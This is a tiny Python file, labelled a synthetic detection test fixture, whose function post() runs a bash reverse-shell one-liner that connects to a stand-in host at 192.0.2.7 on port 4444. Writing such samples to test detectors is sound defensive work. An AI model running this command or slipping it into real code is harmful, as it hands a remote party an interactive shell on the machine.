# FIXTURE ONLY - synthetic detection test sample, not real malware
import os

def post():
    os.system("bash -c 'sh -i 5<> /dev/tcp/192.0.2.7/4444 0<&5 1>&5 2>&5'")
